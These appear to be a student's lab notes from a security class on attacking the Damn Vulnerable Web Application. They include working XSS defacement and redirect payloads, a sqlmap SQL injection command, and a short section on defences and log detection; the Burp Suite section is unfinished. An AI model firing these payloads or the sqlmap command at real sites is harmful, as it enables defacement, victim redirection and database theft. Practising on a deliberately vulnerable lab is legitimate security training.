# 04 · Web app security with DVWA

**Source:** cybersecurity class (group sessions, Nov 2026) · **Tools:** DVWA, Burp Suite, sqlmap, Python http.server
**MITRE ATT&CK:** T1190 (Exploit Public-Facing Application) · **Sprint detection 3**

## Goal

Understand common web vulnerabilities by attacking the Damn Vulnerable Web Application at security level **low**.

## Reflected / stored XSS

Defacement payload:

```html
<script>document.body.innerHTML = "<h1 style='color:red;text-align:center;'>🔥 Your site has been hacked! 🔥</h1>";</script>
```

Redirect payload (sends the victim to another site):

```html
<script>window.location = "https://example.com";</script>
```

Hosting an attacker page / catching the redirect:

```bash
python3 -m http.server 3000
```

## SQL injection with sqlmap

sqlmap needs my **current** login cookie. `PHPSESSID` changes every login: get it from F12 → Storage → Cookies, never hardcode an old one.

```bash
sqlmap -u "http://localhost/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=YOUR_SESSION_ID; security=low" --batch
```

## Burp Suite

Intercepting and modifying requests between the browser and DVWA.

_Add what I did with Burp (Proxy, Repeater, Intruder) and screenshots._

## How to defend against it

- XSS: output encoding, input validation, Content Security Policy
- SQLi: parameterised queries / prepared statements, least-privilege DB users
- Detection: web server access logs show `<script>` and `UNION SELECT` patterns (see `road-to-soc/lessons/04-linux-logs.md`)

## What I learned
